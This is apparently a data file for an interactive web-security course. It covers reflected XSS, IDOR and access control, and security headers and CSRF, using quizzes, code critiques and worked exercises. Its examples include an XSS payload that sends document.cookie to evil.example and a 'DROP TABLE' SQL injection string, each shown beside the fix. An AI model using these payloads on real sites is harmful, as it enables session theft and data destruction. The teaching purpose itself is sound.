            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">DATA</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">ENCODE</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">PAGE</text></svg>"
          },
          "artifact": {
            "caption": "GET /search?q=... + template + served response",
            "type": "log",
            "body": "GET /search?q=&lt;img src=x onerror=fetch('//evil.example/?c='+document.cookie)&gt;\n\n# results.php; the template\n<span class=\"err\">&lt;p&gt;Results for: &lt;?php echo $_GET['q']; ?&gt;&lt;/p&gt;</span>\n<span class=\"hl\">&lt;p&gt;Results for: &lt;?php echo htmlspecialchars($_GET['q'], ENT_QUOTES); ?&gt;&lt;/p&gt;  # fix</span>\n\n# response body actually served (vulnerable version)\n&lt;p&gt;Results for: &lt;img src=x onerror=fetch('//evil.example/?c='+document.cookie)&gt;&lt;/p&gt;",
            "notes": "<p><span class=\"an\">Read</span>The browser parses the echoed payload as markup because the server never encoded it; the <code>onerror</code> handler runs as page JavaScript with the victim's origin and cookies. <code>htmlspecialchars</code> fixes the HTML-text context; attribute and <code>innerHTML</code> sinks need their own encodings.</p>"
          },
          "diagram": {
            "title": "Reflected XSS round trip",
            "svg": "<svg viewBox=\"0 0 720 160\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"20\" y=\"60\" width=\"140\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"90\" y=\"87\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">victim opens link</text><line x1=\"160\" y1=\"82\" x2=\"200\" y2=\"82\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"200,82 190,77 190,87\" fill=\"hsl(217 32% 30%)\"/><rect x=\"200\" y=\"50\" width=\"180\" height=\"64\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"290\" y=\"76\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">server echoes q</text><text x=\"290\" y=\"96\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"11\">unescaped into HTML</text><line x1=\"380\" y1=\"82\" x2=\"420\" y2=\"82\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"420,82 410,77 410,87\" fill=\"hsl(217 32% 30%)\"/><rect x=\"420\" y=\"60\" width=\"130\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"485\" y=\"87\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">browser runs JS</text><line x1=\"550\" y1=\"82\" x2=\"590\" y2=\"82\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"590,82 580,77 580,87\" fill=\"hsl(217 32% 30%)\"/><rect x=\"590\" y=\"60\" width=\"110\" height=\"44\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"645\" y=\"87\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"12\">cookie exfil</text></svg>"
          },
          "recall": "XSS runs attacker JavaScript in the victim's browser. Use context-aware output encoding and textContent instead of innerHTML; HttpOnly protects cookies, not all actions.",
          "quiz": [
            {
              "q": "How does the artifact's fix line change the page when the payload arrives?",
              "o": [
                "The img tag still executes but the fetch is blocked by same-origin policy",
                "The payload renders as literal text; &lt;img ...&gt; appears on screen instead of becoming an element",
                "The cookie header is stripped from the response before rendering",
                "The query string is rejected with a 400 before the template runs"
              ],
              "a": 1,
              "why": "htmlspecialchars turns &lt; into &lt;lt; in the HTML source, so the browser shows text instead of creating an element with a handler.",
              "d": {
                "0": "The same-origin policy permits the fetch; SOP restricts READING cross-origin responses, not sending requests with URL-encoded data, and the exfiltration target happily receives the query string. The payload never executes to fetch anything anyway.",
                "2": "Response headers are untouched by the fix; the change is in the body's CHARACTERS, which is what re-parses as text instead of markup. Nothing about headers or cookies changes at all.",
                "3": "The template runs for every request, malicious or not; nothing in the query string is rejected. The fix changes how characters RENDER, not whether the request is served."
              }
            },
            {
              "q": "Setting HttpOnly on the session cookie: what changes about this payload's impact?",
              "o": [
                "The fetch cannot fire; onerror requires cookie access",
                "document.cookie no longer returns the session ID, but the script can still act as the user from within the page",
                "The browser stops executing scripts in the response body",
                "HttpOnly prevents the payload from being reflected at all"
              ],
              "a": 1,
              "why": "HttpOnly hides the cookie from JS, but same-origin script can still issue authenticated requests; the session is usable without being readable.",
              "d": {
                "0": "onerror needs no cookie access; the fetch fires regardless; only the payload's ability to READ document.cookie changes. The script still acts under the user's session whether or not it can see the jar.",
                "2": "HttpOnly is a cookie attribute with no effect on script execution; that is CSP's job. Do not conflate cookie flags with script gates.",
                "3": "Reflection happens server-side before any cookie attribute matters; the payload appears in the response identically. HttpOnly narrows ONE capability of the script that then runs."
              }
            },
            {
              "q": "An audit finds document.getElementById('out').innerHTML = new URLSearchParams(location.search).get('name') in the app. Best fix?",
              "o": [
                "Escape the value with htmlspecialchars before assigning it",
                "Assign to textContent instead, or sanitize only if HTML is genuinely required",
                "Add the app's domain to the CSP connect-src directive",
                "Move the script tag to the end of the body element"
              ],
              "a": 1,
              "why": "textContent cannot create elements, killing the sink; server-side HTML-escaping is the wrong tool for a DOM-XSS sink, and connect-src governs outbound requests, not injection.",
              "d": {
                "0": "htmlspecialchars is a server-side HTML-text encoder; this sink is client-side DOM fed from location.search; server escaping never touches the value, and the JS-string/HTML-context mismatch is the lesson's own trap repeated.",
                "2": "connect-src governs outbound requests to listed origins; the injected script runs BEFORE any request leaves, and restricting exfil destinations does not stop it acting as the user inside the page.",
                "3": "Script placement changes execution timing, not what a sink can create; a DOM-XSS sink is dangerous wherever the script sits in the document. Fix the sink, not the layout."
              }
            },
            {
              "q": "The injection lesson's core rule: keep data and code separated so the interpreter receives values it cannot confuse with syntax. XSS is the same disease in a different interpreter. Which statement carries that principle into this lesson most precisely?",
              "o": [
                "Both are fixed by validating input length at the boundary",
                "In SQLi the interpreter is the database parser and the separator is the driver's bound parameter; in XSS the interpreter is the browser's HTML/JS parser and the separator is context-aware output encoding; the same principle expressed in a different grammar",
                "XSS is different because it requires input validation rather than output treatment",
                "Both are fixed by the WAF's encoding rules applied at the edge"
              ],
              "a": 1,
              "why": "The mapping holds at principle level: identify the parser that will consume the value, and place the code/data boundary exactly where THAT parser distinguishes value from syntax; the driver's bind for SQL, the sink's encoding for markup and script. Length checks and edge filters are hygiene, not the boundary.",
              "d": {
                "0": "Length validation is hygiene, not separation; a ten-character payload still breaks out of a context. The principle concerns WHO owns the boundary between value and syntax, and validation owns nothing.",
                "2": "Backwards: XSS is the textbook case FOR output treatment because one stored value may reach several sinks with different grammars; input-side treatment cannot know the destination, which is the exact failure the puzzle demonstrated.",
                "3": "Both lessons list WAFs as the fragile layer: payload-matching heuristics that encodings slip past, on an interpreter (the browser) the WAF never sees the output of. The durable boundary lives in application construction."
              }
            }
          ]
        },
        {
          "id": "authz",
          "title": "Broken access control & session attacks",
          "mins": 12,
          "puzzle": {
            "q": "The IDOR fix ships and QA confirms foreign invoice IDs now 404. An auditor then shows you access.log: 'GET /api/invoice/1042 HTTP/1.1\" 200'; the exact line the fix should have made impossible. You reproduce: it 404s for your account. What is the one field access.log is missing that decides whether her finding is real?",
            "hint": "A request line proves what was fetched, never who was entitled to fetch it.",
            "answer": "The identity behind the request. Invoice 1042 belongs to SOME org, and that org's users correctly receive 200s; without joining the session cookie or authentication log to the request, '200 on a foreign object' is indistinguishable from '200 on their own object'. Authorization findings are always relational: request + principal + object owner in one join, which is why the lesson tells you to log authorization failures where analysts can correlate them."
          },
          "analogy": {
            "model": "Authorization is the coat-check: the ticket (your session) gets you into the building, but which locker is yours is written on the stub; and the attendant must check the stub against the locker every single time, even for a regular.",
            "breaks": "The stub model implies one door; real apps have API doors, export doors and mobile-app doors, each with its own attendant who can forget to check; one forgotten door is the load-then-filter leak. And the analogy hides IDOR's specific shape: a guest who reads the neighboring stub NUMBERS (1041, 1042, 1043) and asks for locker 1042; the numbering is public, so the CHECK, not the numbering, must carry the security."
          },
          "practice": {
            "worked": "Read the artifact as an attacker, then as a defender: /api/invoice/1041 returns 200 (own), 1042 returns 200 (foreign; the IDOR), 1043 returns 200. The code loads any row and returns it. Now the defender's version: with filter_by(id=inv_id, org_id=g.user.org_id), the database itself can only return rows of the caller's org; first_or_404 turns a miss into a 404; the attacker walking sequential IDs sees 404s and loses the enumeration oracle. Narrate why scoping the QUERY beats checking ownership after the fetch.",
            "step2": "You may add ONE middleware to the Flask app that kills this IDOR CLASS app-wide, not per-endpoint. What does it check, at which layer, and what does it do on failure?",
            "step2sol": "A policy middleware that runs after authentication and before the handler: it resolves the requested object's owner (or invokes a scoping hook per resource type) and returns 404 on mismatch; centralized so no endpoint can forget. It must cover APIs and export paths alike, and it logs the failure where the SOC can alert on bursts of foreign-ID misses.",
            "step3": "The middleware covers GET /api/invoice/*. Finish the sweep: covered or gap, plus the check each path needs; (a) POST /api/invoice/1042/note; (b) GET /admin/export?uid=337; (c) DELETE /api/invoice/1042; (d) GET /api/me.",
            "step3sol": "(a) Gap; writes need the same object-ownership check plus a role check (may this role add notes?). (b) Gap; exports are the classic forgotten path; uid must be scoped by the authenticated user's org server-side. (c) Gap; deletes need ownership plus an approval-level role. (d) Covered; /api/me derives identity from the session and accepts no client-supplied object id. The sweep rule: every path accepting an object identifier is a suspect until checked.",
            "blank": "Blank slate: your SPA has 60 endpoints and no central policy layer. Write the endpoint-audit procedure; the inventory method for object-taking endpoints, the test matrix of user A requesting user B's objects with expected results, and the access-log evidence you keep; that closes the class, plus the one weekly metric that proves it stays closed."
          },
          "critique": {
            "brief": "A teammate implements this 'admin check' in the export path. It passes the happy-path test. Find the conceptual flaw.",
            "code": "@app.route('/admin/export')\n@login_required\ndef export(uid):\n    # only admins may export arbitrary users\n    <span class=\"err\">if request.referrer and '/admin/' in request.referrer:</span>\n        return generate_export(uid)\n    return generate_export(g.user.id)",
            "fix": "The flaw is trusting the Referer header as authorization: it is client-controlled (any HTTP client sets it freely) and absent on many navigations, so the 'admin check' is a suggestion the attacker forges with one header. The broken assumption is that a header describing the previous page is evidence of entitlement. Fix: authorize from the server-side session; test the role on g.user; and scope uid by that role; the referring URL is context for analytics, never a security decision."
          },
          "intro": "<p><strong>Broken Access Control</strong> is the #1 web vulnerability on the OWASP Top 10. Logging a user in (authentication) only proves who they are; the server must still check on <strong>every single request</strong> whether that user is allowed to view or edit that specific object (authorization). Skipping that check leads to <strong>IDOR</strong> (Insecure Direct Object Reference).</p>",
          "explain": "<div class=\"explain\"><h4>How IDOR works</h4><p>Suppose <code>/api/invoice/1042</code> checks <code>@login_required</code>, then fetches invoice 1042 straight from the database without checking <code>inv.owner_id == current_user.id</code>. Any logged-in user can simply change <code>1042</code> to <code>1043</code> and read someone else's invoice.</p><h4>Vertical vs. horizontal privilege escalation</h4><ul><li><strong>Horizontal</strong>: accessing another user's data at the same permission level (User A reading User B's invoice).</li><li><strong>Vertical</strong>: accessing higher-privilege functions (a normal user calling <code>/admin/export</code>).</li></ul><h4>Common traps</h4><ul><li>Never trust client-side checks (hiding a button in HTML or passing <code>?role=admin</code> in a URL or JSON body). Always verify ownership and role on the server.</li><li>Using random UUIDs instead of sequential numbers makes guessing harder, but it does not replace a real server-side ownership check.</li></ul></div>",
          "simple": {
            "title": "Check the object",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">LOGIN</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">SESSION</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">OWNER CHECK</text></svg>"
          },
          "artifact": {
            "caption": "invoice API (Flask) + access.log",
            "type": "code",
            "body": "@app.route('/api/invoice/&lt;int:inv_id&gt;')\n@login_required\ndef get_invoice(inv_id):\n    inv = db.session.get(Invoice, inv_id)   <span class=\"err\"># loads any row: no owner check</span>\n    return jsonify(inv.to_dict())\n\n# access.log; same session, 90 seconds apart\n\"GET /api/invoice/1041 HTTP/1.1\" 200   <span class=\"cm\"># own invoice</span>\n<span class=\"hl\">\"GET /api/invoice/1042 HTTP/1.1\" 200   # another tenant's invoice; IDOR</span>\n\"GET /api/invoice/1043 HTTP/1.1\" 200\n\n# fix: scope the query itself, don't post-filter\ninv = Invoice.query.filter_by(id=inv_id, org_id=g.user.org_id).first_or_404()",
            "notes": "<p><span class=\"an\">Read</span>The endpoint authenticates but never authorizes: <code>db.session.get()</code> returns any tenant's row. The fix moves ownership <strong>into the query</strong>, so a foreign ID 404s instead of loading-and-filtering.</p>"
          },
          "recall": "Authentication proves identity; authorization checks object ownership and role on every single request on the server. Never trust client-side flags or hidden buttons.",
          "quiz": [
            {
              "q": "Which property of the access.log excerpt distinguishes IDOR from normal use?",
              "o": [
                "Three requests in 90 seconds exceed the API rate limit",
                "Sequential invoice IDs returned 200 to a session that owns only one of them",
                "The requests arrived over HTTP/1.1 rather than HTTP/2",
                "Status 200 proves the session was fully authenticated"
              ],
              "a": 1,
              "why": "Walking sequential IDs with 200s is the IDOR signature; rate limits and protocol versions say nothing about ownership.",
              "d": {
                "0": "Three requests in 90 seconds is ordinary browsing; rate limits say nothing about ownership, and the artifact deliberately uses a plausible pace. The signature is relational: whose objects returned 200 to whose session.",
                "2": "HTTP/1.1 appears on every line of every access log; transport trivia cannot distinguish authorized from unauthorized access. Find the field that varies MEANINGFULLY between the requests.",
                "3": "200 proves authentication and a successful handler run; authorization failures would surface as 403/404, and the point is that the check never ran at all. Authentication succeeding is not authorization existing."
              }
            },
            {
              "q": "A web app issues session IDs by incrementing a counter at login. What is the concrete attack?",
              "o": [
                "CSRF forces the counter to roll back between logins",
                "An attacker predicts or enumerates other users' session IDs and hijacks those sessions directly",
                "The session store grows unbounded and exhausts memory",
                "TLS termination strips the session cookie from forwarded requests"
              ],
              "a": 1,
              "why": "Predictable identifiers make session hijacking an enumeration exercise; use a CSPRNG with sufficient entropy.",
              "d": {
                "0": "CSRF exploits ambient cookie authority; a counter rollback forges nothing, and session fixation is a different, login-time attack. The predictable counter's cost is direct: enumerate and hijack.",
                "2": "Unbounded growth is an operational nuisance, not the security property at stake; a counter that grows forever is still perfectly guessable. Ask what an attacker DOES with predictability.",
                "3": "TLS protects the cookie in transit, but the identifier's VALUE is computable; an attacker need not capture yours to have one. Entropy at generation, not transport, is the control."
              }
            },
            {
              "q": "Where must the 'may this role do this' decision live?",
              "o": [
                "In the JavaScript SPA, checked before each route change to save round trips",
                "Server-side on every request; client-side checks are UX, not security",
                "In a signed JWT claim, since signatures cannot be forged",
                "In the reverse proxy, keyed on the session cookie's first byte"
              ],
              "a": 1,
              "why": "Anything evaluated only in the browser can be bypassed by calling the API directly; signed claims still require server-side evaluation of who may do what.",
              "d": {
                "0": "SPA checks are UX polish; anyone calls the API directly with curl and skips the router entirely. Client-side code is a suggestion offered to friendly users.",
                "2": "A signed claim is DATA: the signature proves the IdP said it, and someone must still EVALUATE whether this claim permits this action on this object. Signing is not deciding.",
                "3": "A proxy keyed on a byte of the session id is neither granular nor meaningful; authorization needs identity plus policy, not header arithmetic. A proxy can ENFORCE a policy, but the decision requires full context."
              }
            },
            {
              "q": "In l1 linux you learned Unix file permissions: the kernel checks owner/group/other bits on every open(), the check is universal and the calling program cannot forget it. Your web app's object check is application code that CAN be forgotten. Map the two models: which property of the kernel's design must the application recreate, and how?",
              "o": [
                "Kernel guarantees are automatic, so the app should store objects as files and inherit chmod security",
                "The kernel's property is a single universal choke point; every access resolves through one check that cannot be bypassed; the application recreates that shape with a central policy layer every request passes through (plus queries scoped at the data layer), because there is no kernel to do it",
                "Applications cannot match kernel guarantees; authorization must move wholesale into the database",
                "File permission bits and RBAC are the same mechanism at different layers"
              ],
              "a": 1,
              "why": "The transferable idea is universality: one enforcement point, every access, no forgotten path. A policy middleware or row-level security implements it; per-endpoint hand-rolled checks recreate exactly the 'one forgotten path leaks' class the kernel made impossible.",
              "d": {
                "0": "Storing objects as files relocates the problem (web-server user permissions, path traversal) without solving per-user authorization; and filesystem bits cannot cleanly express 'org 7 may read invoice 1042' at application scale. The question asks what PROPERTY to recreate, not what to copy.",
                "2": "The database CAN enforce row-level security; a good implementation of the choke point; but 'must move wholesale' overstates it: a policy layer or scoped queries achieve the same universality. The principle is the single enforcement point, wherever it lives.",
                "3": "Both are authorization, but the mechanisms differ: permission bits are per-object triples checked by the kernel on every access; RBAC is a role-to-permission mapping evaluated by application logic. The mapping that matters is the kernel's universal check, not its data model."
              }
            }
          ]
        },
        {
          "id": "hardening",
          "title": "Secure headers, CSRF & secure coding",
          "mins": 11,
          "puzzle": {
            "q": "The artifact shows 'Strict-Transport-Security: max-age=0'. A developer reads it as 'HSTS: configured, zero complaints'. A user's browser will nonetheless happily load http://app.corp.io next session with no downgrade warning. What did max-age=0 instruct the browser to do; and why is that actively worse than omitting the header?",
            "hint": "The header is a persistent instruction stored in the browser; a zero duration is an instruction too.",
            "answer": "max-age=0 tells the browser to DELETE any previously stored HSTS state for the host; it is an un-enforcement instruction with a duration. It is worse than omission because it actively undoes enforcement another page or property set, and in an audit it signals someone thought about the header and chose the value that reverses it; a stronger finding than plain absence."
          },
          "analogy": {
            "model": "Security headers are the building's permanent signage: once painted, every visitor on every day follows them with nobody re-explaining; CSP is the approved-contractor list, HSTS the 'use the secure entrance' rule, cookie flags the badge policy.",
            "breaks": "Signage works on visitors who SEE it; the only sign-reader you get is the browser, and it binds only from the first response that carries the header; HSTS's famous first-visit gap that no amount of painting closes. And signs do not negotiate their wording: a CSP containing 'unsafe-inline' is a sign reading 'any contractor welcome', which is why the header's VALUE, not its presence, carries the security."
          },
          "practice": {
            "worked": "Grade the artifact header by header like an auditor: CSP default-src 'self' is a good skeleton; script-src adding 'unsafe-inline' voids the injection backstop; X-Frame-Options SAMEORIGIN is fine; HSTS max-age=0 is an un-enforce instruction; the cookie line lacks Secure/HttpOnly/SameSite; Server and X-Powered-By leak versions. Narrate which single finding is most load-bearing against the XSS class and why the others rank behind it.",
            "step2": "You may change exactly ONE header value to cut the session-theft impact of the reflected XSS found on another page. Which one, and to what?",
            "step2sol": "Set-Cookie: add HttpOnly; the XSS payload's first move is reading document.cookie, and HttpOnly removes the session identifier from JavaScript reachability. It is not a complete fix (the script still ACTS as the user), but it is the highest-value one-line change against session theft specifically.",
            "step3": "HttpOnly is set. Finish the grading: for (a) 'unsafe-inline' in script-src, (b) max-age=0, (c) missing SameSite; state the corrected value and the attack class each correction blunts.",
            "step3sol": "(a) Replace with nonce- or hash-based script-src; blunts stored/reflected XSS execution. (b) max-age=31536000 with includeSubDomains; blunts downgrade/SSL-stripping on repeat visits. (c) SameSite=Lax; blunts cross-site forged requests riding ambient cookies (CSRF). Each header maps to one attack class; grading means naming the class, not admiring the header.",
            "blank": "Blank slate: a new service ships with zero security headers. Write the rollout plan; initial values, report-only phases, the breakage you expect per header, and the curl verification command with expected output; that reaches a defensible baseline in two weeks without breaking the partner iframe integration."
          },
          "critique": {
            "brief": "A teammate 'tightens' the CSP below; the app breaks for logged-in users on the legacy page, so he adds the escape hatches and calls it done. Find the conceptual flaw.",
            "code": "Content-Security-Policy: default-src 'self';\n  script-src 'self' 'unsafe-inline' 'unsafe-eval' <span class=\"err\">*.googletagmanager.com *.hotjar.com *.cdn.jsdelivr.net</span>;\n  object-src 'none'\n# comment: \"vendor allowlist added; policy is safe now\"",
            "fix": "The flaw is that 'unsafe-inline' plus 'unsafe-eval' makes the vendor allowlist decorative: an injected inline script runs under the policy regardless of which hosts are listed, and unsafe-eval reopens the code-generation sinks (the eval case from the xss lesson). The broken assumption is that listing hosts adds security while inline execution remains permitted. Fix: nonce- or hash-based script-src for first-party code, vendors loaded as pinned SRI'd modules, and unsafe-eval dropped unless a framework hard-requires it; with report-only rollout to find the breakage first."
          },
          "intro": "<p>HTTP security headers and cookie flags tell the browser how to protect your app even when something goes wrong. Key defenses include <strong>CSP</strong> (restricting which scripts can run), <strong>HSTS</strong> (forcing HTTPS), secure cookie flags (<code>Secure</code>, <code>HttpOnly</code>, <code>SameSite</code>), and <strong>CSRF tokens</strong> to stop forged cross-site requests.</p>",
          "explain": "<div class=\"explain\"><h4>Essential browser security headers</h4><ul><li><strong>Content-Security-Policy (CSP)</strong>: restricts where scripts, styles, and frames can load from. Using random per-request <code>nonce</code> values blocks injected XSS scripts; adding <code>'unsafe-inline'</code> weakens CSP badly.</li><li><strong>Strict-Transport-Security (HSTS)</strong>: tells browsers to only use HTTPS for a set time (like <code>max-age=31536000</code>). Setting <code>max-age=0</code> actually <strong>disables</strong> HSTS!</li><li><strong>Cookie flags</strong>: <code>Secure</code> (HTTPS only), <code>HttpOnly</code> (blocks JS from reading the cookie), and <code>SameSite=Lax</code> or <code>Strict</code> (limits cross-site cookie sending).</li></ul><h4>Stopping CSRF (Cross-Site Request Forgery)</h4><p>In a CSRF attack, a malicious site tricks a victim's browser into sending an authenticated request (with cookies automatically attached) to your app. Stop it with unpredictable per-session <strong>CSRF tokens</strong> verified on the server, paired with <code>SameSite</code> cookies.</p><h4>Common traps</h4><ul><li>Do not leave <code>'unsafe-inline'</code> or <code>'unsafe-eval'</code> in a production CSP script-src directive.</li><li>Removing banner headers like <code>X-Powered-By</code> reduces noise, but never replaces patching old software like PHP 7.4.</li></ul></div>",
          "simple": {
            "title": "Header controls",
            "svg": "<svg viewBox=\"0 0 720 140\" xmlns=\"http://www.w3.org/2000/svg\"><rect x=\"60\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"140\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">HSTS</text><line x1=\"220\" y1=\"70\" x2=\"280\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"280,70 270,65 270,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"280\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(142 76% 36%)\"/><text x=\"360\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(142 76% 36%)\" font-family=\"monospace\" font-size=\"14\">CSP</text><line x1=\"440\" y1=\"70\" x2=\"500\" y2=\"70\" stroke=\"hsl(217 32% 30%)\"/><polygon points=\"500,70 490,65 490,75\" fill=\"hsl(217 32% 30%)\"/><rect x=\"500\" y=\"35\" width=\"160\" height=\"70\" fill=\"none\" stroke=\"hsl(217 32% 30%)\"/><text x=\"580\" y=\"74\" text-anchor=\"middle\" fill=\"hsl(215 20% 65%)\" font-family=\"monospace\" font-size=\"14\">COOKIES</text></svg>"
          },
          "artifact": {
            "caption": "curl -sI https://app.corp.io",
            "type": "terminal",
            "body": "HTTP/1.1 200 OK\nServer: nginx/1.18.0\nX-Powered-By: PHP/7.4.3\nSet-Cookie: sid=b31f...; Path=/\n<span class=\"hl\">Content-Security-Policy: default-src 'self'; script-src 'self' 'unsafe-inline'</span>\nX-Frame-Options: SAMEORIGIN\n<span class=\"err\">Strict-Transport-Security: max-age=0</span>",
            "notes": "<p><span class=\"an\">Read</span>Three findings: the session cookie lacks <code>Secure; HttpOnly; SameSite</code>; <code>'unsafe-inline'</code> defeats most of CSP's XSS value; and <code>max-age=0</code> tells browsers to <strong>drop</strong> their HSTS state; the opposite of enforcing it. The version headers just widen recon.</p>"
          },
          "recall": "Use strict CSP (with nonces, no unsafe-inline), HSTS with a real max-age, cookies with Secure/HttpOnly/SameSite, and server-checked CSRF tokens.",
          "quiz": [
            {
              "q": "In the artifact response, which single header change most reduces XSS impact for this app?",
              "o": [
                "Remove the Server and X-Powered-By headers to hide versions",
                "Replace 'unsafe-inline' with nonces or hashes in the script-src directive",
                "Switch X-Frame-Options from SAMEORIGIN to DENY",
                "Raise the HSTS max-age from 0 to 31536000"
              ],
              "a": 1,
              "why": "With 'unsafe-inline', any injected inline script executes; nonces/hashes block it while keeping the framework working. The other changes help other problems.",
              "d": {
                "0": "Stripping version headers narrows recon; useful hygiene with zero effect on whether an injected script executes. Match the change to the attack class the question names.",
                "2": "DENY versus SAMEORIGIN governs who may FRAME the page (clickjacking), not what scripts run; a different vulnerability class entirely.",
                "3": "HSTS hardens transport against downgrades; the XSS payload rides perfectly good HTTPS. Transport controls never touch script execution."
              }
            },
            {
              "q": "The session cookie is set with SameSite=None; Secure and /transfer has no CSRF token. Which attack works?",
              "o": [
                "A page on another origin can POST to /transfer while the victim's browser attaches the session cookie",
                "The attacker reads the transfer confirmation page cross-origin from their own site",
                "The attacker brute-forces the sid value offline from captured traffic",
                "The attacker downgrades the connection to HTTP and replays the cookie"
              ],
              "a": 0,
              "why": "SameSite=None sends the cookie on all cross-site requests, so forged form posts carry full authentication; exactly what a token defends against.",
              "d": {
                "1": "Cross-origin READING of the response is blocked by same-origin policy regardless of cookies; CSRF's power is causing a STATE CHANGE blind, which a forged POST does. The attack never needs to see the confirmation page.",
                "2": "Under Secure and TLS, cookie values are not brute-forceable from network capture; and session strength is not the CSRF question. Stay on ambient cookie authority.",
                "3": "Downgrade is HSTS's domain and the cookie already carries Secure; the forgery rides the victim's own HTTPS session. The mechanism is the browser attaching cookies, not transport tricks."
              }
            },
            {
              "q": "A teammate proposes replacing CSRF tokens with a check that the Origin header equals the app's domain. Why is the token stronger?",
              "o": [
                "Tokens are encrypted; Origin headers are transmitted in plaintext",
                "Origin can be absent on some requests and is client-controlled; an unpredictable per-session token cannot be forged cross-site",
                "Tokens travel in the URL so intermediaries can verify them",
                "Origin checks fail behind CDNs that rewrite headers"
              ],
              "a": 1,
              "why": "Origin is attacker-influenced and not always present; a cryptographically random token bound to the session is unguessable from another origin.",
              "d": {
                "0": "Token encryption is irrelevant; the token's power is that the attacker cannot OBTAIN or guess it from another origin; Origin headers travel the same wires either way. The option misidentifies where the token's value lives.",
                "2": "Tokens do not travel in the URL; and URL-borne secrets leak via Referer, history and logs anyway. The option's confidence is inverted on both counts.",
                "3": "CDN rewriting is a real operational annoyance but not the deciding weakness; the header is client-controlled and sometimes ABSENT, while the token is unguessable rather than merely harder to rewrite."
              }
            },
            {
              "q": "The netsec firewall lesson's baseline was default DROP plus explicit permits; CSP is the same shape for scripts. Map the analogy exactly; and identify where it genuinely breaks.",
              "o": [
                "default-src 'self' is the default DROP and every script-src entry is an explicit permit; the analogy breaks because CSP violations are logged rather than blocked",
                "default-src 'self' is the default DROP and nonces/hashes are the per-service permits; the analogy breaks on failure mode; a firewall misorder leaks quietly while a CSP mistake breaks the page loudly, which is why report-only rollout exists",
                "CSP is a deny-list like iptables INPUT rules; the analogy breaks because CSP is stateful",
                "default-src is the conntrack table and script-src is the ESTABLISHED state rule"
              ],
              "a": 1,
              "why": "The structural mapping is allowlist-by-identity over a default deny, and nonces/hashes are the per-page grants. The honest break is the failure mode: firewall ordering mistakes leak silently for years, CSP mistakes break visibly; a property that shapes rollout, not the security model itself.",
              "d": {
                "0": "Report-only MODE exists, but an enforcing CSP blocks; the console warning is the report OF the block. The analogy's real break is subtler and concerns what CSP can and cannot govern, not whether it acts.",
                "2": "CSP is an ALLOW-list; default deny with named grants. Calling it a deny-list inverts the model, and 'stateful' describes connection tracking, not per-document content policy.",
                "3": "default-src is the POLICY, not a state engine; CSP has no conntrack analogue at all; it is stateless per document. Keep the mapping at the rule-structure level or it collapses."
              }
            }
          ]
        }
      ],
      "challenge": [
        {
          "q": "POST /api/search with a q of '; DROP TABLE logs;-- returns 500, yet the logs table survives and the app builds queries by concatenation. Best reading of the 500?",
          "o": [
            "The DROP TABLE executed silently and the 500 is a cache miss",
